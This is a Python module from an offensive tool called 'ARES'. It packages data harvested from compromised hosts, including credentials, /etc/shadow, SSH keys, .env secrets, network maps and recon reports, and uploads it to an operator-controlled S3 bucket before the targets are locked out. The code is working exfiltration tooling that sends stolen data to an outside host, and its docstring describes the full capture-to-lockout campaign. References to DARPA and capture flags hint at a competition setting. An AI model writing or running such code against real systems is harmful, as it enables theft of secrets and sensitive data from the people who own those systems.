"""ARES - Data Exfiltration Module (S3 Upload)
=============================================
Before locking a captured system down with PQC, we need to get all
the harvested intelligence OFF the target and into our secure storage.

THE PIPELINE:
  CAPTURE -> RECON -> SPREAD -> HARVEST -> **EXFIL TO S3** -> LOCKOUT

WHY EXFIL BEFORE LOCKOUT:
  Once we PQC-lock the system, even WE can't easily get back in without
  our keys. So we upload everything first:
  - Harvest manifest (JSON index of everything found)
  - Credential files (SSH keys, password hashes, API tokens)
  - Configuration files (database configs, app configs, .env files)
  - Network maps (topology, ARP tables, routes)
  - Recon reports (per-host reconnaissance data)
  - Screenshots / proof of capture (flag files, website replacements)

S3 STRUCTURE:
  s3://ares-exfil-{bucket}/
    campaigns/
      {campaign_id}/
        manifest.json           # Master index of everything
        hosts/
          {ip}/
            recon.json           # Full recon report
            credentials.json     # All creds found on this host
            network_map.json     # Network data from this host
            files/
              shadow             # /etc/shadow
              ssh_keys/          # Harvested SSH keys
              configs/           # Config files with secrets
        evidence/
          flags.json             # Proof of capture
          screenshots/           # Website replacements
          timeline.json          # Attack timeline
        summary.json             # Campaign summary for DARPA

SECURITY:
  - All uploads are encrypted with AES-256 (SSE-S3)
  - Campaign ID is a UUID (no PII in bucket paths)
  - Credentials in environment or IAM role (never hardcoded)
  - Bucket policy restricts access to ARES operator

USAGE:
  exfil = Exfiltrator(bucket='ares-exfil-2026')
  exfil.add_campaign_data(iterator_result, harvest_manifest)
  result = await exfil.upload_all()
  print(f'Uploaded {result["files_uploaded"]} files to S3')
  # NOW safe to PQC-lock the targets
"""

from __future__ import annotations
import asyncio
import json
import os
import time
import uuid
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

# Load AWS credentials from .env if present
_env_path = Path(__file__).parent.parent / '.env'
if _env_path.exists():
    for line in _env_path.read_text().splitlines():
        if '=' in line and not line.startswith('#'):
            key, val = line.split('=', 1)
            os.environ.setdefault(key.strip(), val.strip())


@dataclass
class ExfilResult:
    """Results from an exfiltration operation."""
    campaign_id: str = ""
    bucket: str = ""
    files_uploaded: int = 0
    bytes_uploaded: int = 0
    hosts_covered: int = 0
    upload_duration: float = 0.0
    s3_prefix: str = ""
    errors: list = field(default_factory=list)
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict:
        return self.__dict__


class Exfiltrator:
    """Uploads all harvested data to S3 before PQC lockout.

    Packages recon reports, credentials, network maps, and evidence
    into a structured S3 prefix. Encrypts everything server-side.

    Args:
        bucket: S3 bucket name (must exist, ARES operator must have write access)
        region: AWS region (default: us-east-1)
        campaign_id: Optional campaign ID (auto-generated UUID if not provided)
    """

    def __init__(self, bucket: str = "ares-exfil-2026",
                 region: str = "us-east-1",
                 campaign_id: str = ""):
        self.bucket = bucket
        self.region = region
        self.campaign_id = campaign_id or str(uuid.uuid4())[:12]
        self.prefix = f'campaigns/{self.campaign_id}'

        # Files queued for upload: [(s3_key, content_bytes)]
        self._upload_queue: list[tuple[str, bytes]] = []

        # Try to initialize S3 client
        self._s3_client = None
        try:
            import boto3
            self._s3_client = boto3.client('s3', region_name=region)
        except ImportError:
            pass  # boto3 not installed — will save locally instead

    def _queue_upload(self, key: str, data: any):
        """Add a file to the upload queue.

        Args:
            key: S3 key path (relative to campaign prefix)
            data: String, dict (will be JSON-encoded), or bytes
        """
        full_key = f'{self.prefix}/{key}'

        # Convert data to bytes
        if isinstance(data, dict) or isinstance(data, list):
            content = json.dumps(data, indent=2, default=str).encode('utf-8')
        elif isinstance(data, str):
            content = data.encode('utf-8')
        elif isinstance(data, bytes):
            content = data
        else:
            content = str(data).encode('utf-8')

        self._upload_queue.append((full_key, content))

    def add_iterator_result(self, iterator_result: dict):
        """Package network iterator results for upload.

        Takes the IteratorResult.to_dict() output and creates
        per-host files plus a campaign summary.

        Args:
            iterator_result: Dict from NetworkIterator.spread().to_dict()
        """
        # Campaign summary
        self._queue_upload('summary.json', {
            'campaign_id': self.campaign_id,
            'timestamp': time.time(),
            'total_captured': iterator_result.get('total_captured', 0),
            'total_attempted': iterator_result.get('total_attempted', 0),
            'duration': iterator_result.get('duration', 0),
            'credentials_found': iterator_result.get('credentials_found', 0),
            'ssh_keys_found': iterator_result.get('ssh_keys_found', 0),
        })

        # Per-host data
        for ip, host_data in iterator_result.get('hosts', {}).items():
            safe_ip = ip.replace('.', '_')  # S3-safe filename
            self._queue_upload(f'hosts/{safe_ip}/status.json', host_data)

    def add_harvest_manifest(self, manifest: dict):
        """Package harvest manifest for upload.

        Takes the DataHarvester.harvest_all() output and organizes
        items by host and tier.

        Args:
            manifest: Dict from DataHarvester.harvest_all()
        """
        # Full manifest
        self._queue_upload('manifest.json', manifest)

        # Organize items by host
        by_host: dict[str, list] = {}
        for item in manifest.get('items', []):
            host = item.get('host', 'unknown')
            by_host.setdefault(host, []).append(item)

        for host, items in by_host.items():
            safe_host = host.replace('.', '_')

            # Credentials file (Tier 1 items)
            creds = [i for i in items if i.get('tier') == 1]
            if creds:
                self._queue_upload(f'hosts/{safe_host}/credentials.json', creds)

            # High-value files (Tier 2)
            high = [i for i in items if i.get('tier') == 2]
            if high:
                self._queue_upload(f'hosts/{safe_host}/high_value.json', high)

            # Intelligence (Tier 3)
            intel = [i for i in items if i.get('tier') == 3]
            if intel:
                self._queue_upload(f'hosts/{safe_host}/intelligence.json', intel)

    def add_recon_reports(self, reports: dict):
        """Package per-host recon reports.

        Args:
            reports: Dict mapping IP -> ReconReport.to_dict()
        """
        for ip, report in reports.items():
            safe_ip = ip.replace('.', '_')
            self._queue_upload(f'hosts/{safe_ip}/recon.json', report)

    def add_evidence(self, evidence: dict):
        """Add proof-of-capture evidence.

        Args:
            evidence: Dict with flags, screenshots, timeline, etc.
        """
        self._queue_upload('evidence/capture_proof.json', evidence)

        # Attack timeline
        if 'timeline' in evidence:
            self._queue_upload('evidence/timeline.json', evidence['timeline'])

    def add_raw_file(self, key: str, content: str):
        """Add any raw file to the upload queue.

        Args:
            key: Relative path under the campaign prefix
            content: File content as string
        """
        self._queue_upload(key, content)

    async def upload_all(self) -> ExfilResult:
        """Upload all queued files to S3 (or save locally if S3 unavailable).

        Uploads are done with AES-256 server-side encryption.
        If boto3 is not installed or S3 is unreachable, falls back
        to saving files locally under data/exfil/{campaign_id}/.

        Returns:
            ExfilResult with upload stats
        """
        start = time.time()
        result = ExfilResult(
            campaign_id=self.campaign_id,
            bucket=self.bucket,
            s3_prefix=self.prefix,
        )

        total_bytes = 0

        if self._s3_client:
            # ── Upload to S3 ──
            for key, content in self._upload_queue:
                try:
                    self._s3_client.put_object(
                        Bucket=self.bucket,
                        Key=key,
                        Body=content,
                        ServerSideEncryption='AES256',  # Encrypt at rest
                        ContentType='application/json' if key.endswith('.json') else 'application/octet-stream',
                        Metadata={
                            'campaign': self.campaign_id,
                            'source': 'ares',
                        }
                    )
                    result.files_uploaded += 1
                    total_bytes += len(content)
                except Exception as e:
                    result.errors.append(f'{key}: {str(e)[:100]}')
        else:
            # ── Fallback: Save locally ──
            local_dir = Path('data/exfil') / self.campaign_id
            local_dir.mkdir(parents=True, exist_ok=True)

            for key, content in self._upload_queue:
                try:
                    # Remove the campaign prefix for local path
                    relative = key.replace(f'{self.prefix}/', '')
                    file_path = local_dir / relative
                    file_path.parent.mkdir(parents=True, exist_ok=True)
                    file_path.write_bytes(content)
                    result.files_uploaded += 1
                    total_bytes += len(content)
                except Exception as e:
                    result.errors.append(f'{key}: {str(e)[:100]}')

            result.bucket = f'local:data/exfil/{self.campaign_id}'

        result.bytes_uploaded = total_bytes
        result.upload_duration = time.time() - start
        result.hosts_covered = len(set(
            k.split('/')[2] for k, _ in self._upload_queue
            if len(k.split('/')) > 2 and k.split('/')[1] == 'hosts'
        )) if self._upload_queue else 0

        # Save the exfil result itself
        result_path = Path('data/exfil') / f'{self.campaign_id}_result.json'
        result_path.parent.mkdir(parents=True, exist_ok=True)
        with open(result_path, 'w') as f:
            json.dump(result.to_dict(), f, indent=2)

        return result

    def get_queue_stats(self) -> dict:
        """Get stats about what's queued for upload."""
        total_bytes = sum(len(c) for _, c in self._upload_queue)
        return {
            'files_queued': len(self._upload_queue),
            'total_bytes': total_bytes,
            'total_mb': round(total_bytes / (1024 * 1024), 2),
            'campaign_id': self.campaign_id,
            'bucket': self.bucket,
        }
